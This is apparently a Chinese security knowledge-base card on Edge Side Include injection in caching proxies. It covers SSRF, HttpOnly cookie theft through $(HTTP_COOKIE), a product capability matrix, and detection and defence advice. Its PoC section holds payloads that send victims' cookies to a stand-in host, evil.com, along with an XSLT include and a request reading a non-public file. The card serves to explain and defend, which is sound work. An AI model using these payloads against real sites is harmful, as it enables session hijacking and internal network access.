---
id: web-generic-ssrf-esi-include-vars-cookie-exfil-proxy-matrix
title: Edge Side Include（ESI）注入：代理解析用户输入中的 esi:include 造成 SSRF，借 $(HTTP_COOKIE) 变量把含 HttpOnly 的 Cookie 外带到攻击者 URL（Squid3/Varnish/Fastly/Akamai ETS/Node 能力矩阵与 ESI_DISABLE_XML_CHECK 变体）
type: scenario
domain: web
path: web/generic/ssrf
technique: esi-include-vars-ssrf-cookie-exfil
tags:
- web
- esi
- edge-side-include
- ssrf
- cookie-theft
- httponly-bypass
- varnish
- squid
- fastly
- akamai
- nodejs
- cache-proxy
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1314
  verified_at: '2026-12-15T23:48:59+08:00'
  notes: '已对照原文全文与3张图片核对：能力矩阵表（img01）与卡片表格逐格一致；img02 的 /image.php?b=...<esi:include src="secret.txt"> 与响应 Content-Type: image/png 中嵌入 ThisFileIsNotPublicFacing 的描述一致；img03 Shodan 结果（1,115 条、Akamai 700、Amazon 48、HTTP 994/HTTPS 119）一致；HTTP_COOKIE 变量语法、ESI_DISABLE_XML_CHECK、dca=xslt、<esi:debug/> 等要点与原文相符。dedup 其余候选仅 related（SSI 注入等不同机制）；无CTF名，domain=web 与 path 一致，无sources；无受影响版本号，未 set-versions；无 CVE 编号。未验证点：本方未实机复现，Akamai 结论仅原文公开测试镜像。已 verify。'
url: /docs/web/generic/ssrf/web-generic-ssrf-esi-include-vars-cookie-exfil-proxy-matrix/
draft: false
kb_aliases:
- ESI 注入
- Edge Side Include 注入
- esi:include SSRF
- $(HTTP_COOKIE) 窃取 Cookie
- ESI vars 变量外带
- Surrogate-Control ESI/1.0
- Varnish ESI 注入
- Akamai ETS ESI
- ESI_DISABLE_XML_CHECK
- nodesi ESI 注入
---

## 一句话结论

边缘缓存/反向代理（Varnish、Squid3、Fastly、Akamai ETS、NodeJS' esi/nodesi 等）会解析上游响应中的 ESI（Edge Side Include）标签；当应用把用户输入未经转义反射进会被代理解析的响应体时，攻击者插入 `<esi:include src="...">` 即可让代理替自己向任意 URL 发起请求（SSRF），并在支持 ESI vars 的引擎中用 `$(HTTP_COOKIE)`/`$(HTTP_COOKIE{'JSESSIONID'})` 把用户 Cookie（含 HttpOnly）拼进 src URL 外带到攻击者服务器。各产品在 vars/上游头要求/主机白名单上差异很大（能力矩阵决定 payload 变体）；Varnish 默认只解析首个非零字符为 `<` 的响应，一旦关闭该检查（`ESI_DISABLE_XML_CHECK`，如为在 JSON/CSS 中使用 ESI include），JSON、图片上传等任意响应中的 ESI 标签也会被执行。

## 原理

- **ESI 与解析位置**：Edge Side Include 是边缘缓存代理的响应拼装指令（类似 SSI）。代理先从上游服务器取回响应，再在边缘侧解析并执行其中的 ESI 标签——`<esi:include src="...">` 会让代理发起一次新的（子）请求并把返回内容嵌入最终响应。标签的解析发生在代理，不在用户浏览器。
- **注入成因**：上游应用把用户可控输入反射进响应体且未做 ESI 字符转义/过滤，同时该响应经过启用 ESI 的代理 → 用户输入里的 `<esi:include>` 被代理解析执行。无论使用什么框架/语言，根源都是开发者没有清理用户输入（原文：可参考 XSS 的防护思路）。
- **三种效果**（原文总结）：
  1. **SSRF**：`<esi:include src="http://evil.com/...">` 让代理服务器替攻击者请求内外部 URL。
  2. **窃取 Cookie / 绕过 HttpOnly**：支持 ESI vars 的引擎会在 src 属性中展开变量——`$(HTTP_COOKIE)` 展开为全部 Cookie，`$(HTTP_COOKIE{'JSESSIONID'})` 展开为指定名 Cookie；代理据此请求攻击者 URL，就把受害者 Cookie 带进了请求行/路径。
  3. **绕过 XSS Filter**（原文系列总结中列举，本文未展开细节）：代理侧拼接引入的内容不经过针对用户输入的 XSS 过滤。
- **产品能力矩阵**（原文实测表，img01）：

  | Software | Includes | Vars | Cookies | Upstream Headers Required | Host Whitelist |
  |---|---|---|---|---|---|
  | Squid3 | Yes | Yes | Yes | Yes | No |
  | Varnish Cache | Yes | No | No | Yes | Yes |
  | Fastly | Yes | No | No | No | Yes |
  | Akamai ESI Test Server (ETS) | Yes | Yes | Yes | No | No |
  | NodeJS' esi | Yes | Yes | Yes | No | No |
  | NodeJS' nodesi | Yes | No | No | No | Optional |

  - “Upstream Headers Required = Yes” 表示只有来自上游服务器（带有效上游标记/头）的响应才执行 ESI 语句；“Host Whitelist = Yes” 表示 include 引用的主机名必须在白名单内，否则 SSRF 只能打白名单主机。
- **Varnish 特有约束与绕过**：
  - 只有响应体第一个非零字符为 `<` 时 Varnish 才解析 ESI（避免对图片等二进制做无谓解析）。因此在 JSON/CSS 里想用 ESI include，开发者可关闭该检查（`ESI_DISABLE_XML_CHECK`）。
  - 关闭该检查后，所有响应中的 ESI 标签都会被处理：攻击者可把 ESI 标签嵌入良性内容（JSON API、图像响应）中，或利用文件上传功能（如头像上传）上传内嵌 ESI 标签的文件，经代理返回即触发 ESI 注入（原文 img02：`GET /image.php?b=NOT-A-LESSER-THAN-CHARACTER<esi:include src="secret.txt">` 的响应 `Content-Type: image/png`、`X-Powered-By: PHP/7.2.3`，但响应体已包含被 include 的 `secret.txt` 内容 `ThisFileIsNotPublicFacing`）。
  - Varnish 仅在来自上游服务器且符合 VCL 的响应里执行 ESI，且有主机白名单，任意主机 SSRF 会被重定向回上游；Varnish 不支持 ESI vars（`$(HTTP_COOKIE)` 无效）。
- **其他产品要点**：
  - **Squid3**：支持 vars/cookies，但无法按名取单个 Cookie（`$(HTTP_COOKIE)` 只能一次性取出全部 Cookie）；且要求上游头。原文另测出 Squid 的两个 ESI 解析 NULL 解引用 DoS（CVE-2018-1000024/CVE-2018-1000027），属拒绝服务，不在本卡范围。
  - **Fastly**：后端与 Varnish 相似，但解析 ESI include 不要求代理服务器标头，有主机白名单，不支持 vars。
  - **Akamai ETS**：支持 vars/cookies（`$(HTTP_COOKIE{'JSESSIONID'})`）；`<esi:debug/>` 可开调试信息泄露文件/环境变量；`dca="xslt"` 可拉取 XML/XSLT 做 XSLT 转换，其底层 Xalan 不解析外部 DTD，只能做到 XXE→SSRF（原文认为鸡肋）；billion laughs 可打 DoS（排除）。注意这只是公开的 Akamai 测试 Docker 镜像（mod_esi.so），不代表 Akamai 生产环境：真实 Akamai 默认不开启 ESI，并有主机白名单/WAF 等防护。
  - **NodeJS' esi / nodesi**：esi 模块支持 include/vars/cookies，无上游头要求与白名单；nodesi 只支持 include，可选白名单，其文档有专门安全章节。

## 触发条件

- 目标站点前有启用 ESI 的边缘代理/缓存（Varnish、Squid3、Fastly、Akamai ETS、NodeJS esi/nodesi 等）。
- 上游应用把用户可控输入反射进被代理解析的响应体，且未转义/过滤 `<esi:`、`$(` 等特征。
- 各引擎限制需满足：要求上游头的产品（Squid3、Varnish）响应必须来自上游；主机白名单（Varnish/Fastly，nodesi 可选）会限制 include 目标；仅支持 vars 的引擎才能用 `$(HTTP_COOKIE)` 窃 Cookie（Varnish/Fastly/nodesi 不支持）。
- Varnish 默认响应体首个非零字符须为 `<`；否则需要目标关闭了 `ESI_DISABLE_XML_CHECK`（为在 JSON/CSS 使用 ESI include 而设置），或把 ESI 标签注入到首字符为 `<` 的响应中。
- 攻击者能接收回连（HTTP 服务器/日志）以读取泄漏的 Cookie 或验证 SSRF。

## 利用步骤

1. **发现 ESI**：观察响应头是否含 `Surrogate-Control: content="ESI/1.0"`（提示上游可能含 ESI 标签）；该头常被代理/负载均衡移除，不可只靠它。可参考 Shodan 搜索 `Surrogate-Control: content="ESI/1.0"`（原文 img03：1,115 条结果，主要 Akamai Technologies 700、Amazon.com 48，服务 HTTP 994/HTTPS 119），再逐个发测试 payload。
2. **判定产品能力**：结合响应头（如 `X-Varnish`、`Via`、`Server` 等）和测试 payload 判断是否支持 include、是否支持 vars/Cookie、是否要求上游头、是否有主机白名单。
3. **找反射点**：寻找用户输入（URL 参数、评论、文件名等）被原样写入 HTML/JSON/CSS/图片等响应且经代理的位置。
4. **构造 payload**：
   - 纯 SSRF：`<esi:include src="http://attacker.example/"/>`；
   - 窃 Cookie（支持 vars 的引擎）：`<esi:include src="http://evil.com/$(HTTP_COOKIE)"/>` 或 `$(HTTP_COOKIE{'JSESSIONID'})`。
5. **触发并回收**：访问带 payload 的页面/上传文件，观察攻击者服务器收到的请求（路径中带出 Cookie 值）或代理回连内网地址的结果；Varnish 场景若响应首字节非 `<`，寻找/利用 `ESI_DISABLE_XML_CHECK` 生效的 JSON/图片上传点，把标签嵌入上传文件或画像响应。
6. **利用结果**：用外带出的 JSESSIONID 等会话 Cookie 登录受害者会话（绕过 HttpOnly），或借代理发起受限网络 SSRF。

## PoC

```text
# Squid3 / NodeJS' esi：一次性取全部 Cookie（Squid 不支持按名取单个）
<esi:include src="http://evil.com/$(HTTP_COOKIE)"/>

# Akamai ETS：按名取指定 Cookie
<esi:include src="http://evil.com/$(HTTP_COOKIE{'JSESSIONID'})"/>

# 纯 SSRF
<esi:include src="http://evil.com/"/>

# Akamai ETS 的 XSLT（dca）——XXE->SSRF（仅测试镜像成立）
<esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl" />
```

Varnish 关闭首字节检查（`ESI_DISABLE_XML_CHECK`）时的图片响应演示（原文 img02）：

```http
GET /image.php?b=NOT-A-LESSER-THAN-CHARACTER<esi:include src="secret.txt"> HTTP/1.1
Host: varnish-esi.xyz

HTTP/1.1 200 OK
X-Powered-By: PHP/7.2.3
Content-Type: image/png
X-Varnish: 62
...
PNG... 响应体为二进制图片，但已嵌入 secret.txt 内容 ThisFileIsNotPublicFacing
```

说明：原文未给出完整可复现环境；本会话未实机验证。Akamai 部分仅在公开 ETS Docker 测试镜像上成立。

## 变体与关联

- **Varnish ESI src 的 CRLF 注入**（同一篇文章的另一漏洞）：`<esi:include src>` 不转义 CR/LF 导致头注入/HTTP Response Splitting → [[web-generic-crlf-varnish-esi-include-src-header-injection]]。
- **能力差异变体**：支持 vars 的引擎（Squid3/Akamai ETS/NodeJS esi）可 `$(HTTP_COOKIE)` 外带 Cookie；不支持 vars 的（Varnish/Fastly/nodesi）只能 SSRF/包含内容；要求上游头的产品需把 payload 放进上游响应；主机白名单产品只能打白名单内主机（可结合 SSRF 绕过卡）。
- **输入载体变体**：反射参数、留言/评论、上传文件（图片头像等）内嵌标签；`ESI_DISABLE_XML_CHECK` 生效时 JSON/CSS/图片等非 HTML 响应也可被解析。
- **关联**：[[web-generic-ssrf-gitlab-cve-2021-22214-ci-lint-include-remote-ssrf]]（另一“远程 include 特性”SSRF）；[[web-generic-cache-poisoning-fastly-host-header-whitelist-confusion]]（Fastly 主机白名单相关）。
- **边界**：无 ESI 代理/已转义输入时失效；Varnish 未关首字节检查且响应非 `<` 开头时不解析；Akamai ETS 结论不直接外推生产 Akamai；Squid 的两个 NULL 解引用 CVE 是 DoS（不建卡）。

## 检测与防御

- **检测**：响应头含 `Surrogate-Control: content="ESI/1.0"` 或 `X-Varnish`/`Via` 等缓存代理指纹，且应用反射用户输入；请求参数/上传文件中出现 `<esi:`、`esi:include`、`$(HTTP_COOKIE)`、`$(HTTP_COOKIE{`、`dca="xslt"`、`<esi:debug` 等；代理/上游日志中出现因 ESI 子请求产生的异常回连（受害者 Cookie 出现在 URL 查询/路径）。
- **防御**：净化用户输入（按 XSS 思路 HTML 编码 `<`、`&`，或直接拒绝 ESI 标签/`$(` 变量语法），不要让用户输入进入被 ESI 解析的响应；在代理侧对响应做 ESI 标签白名单/转义；不需要 ESI 就关闭该功能；配置 Host 白名单把 include 限制在可信主机；保持代理更新；供应商/文档应明确提示启用 ESI 的风险并通知用户可能的注入面。
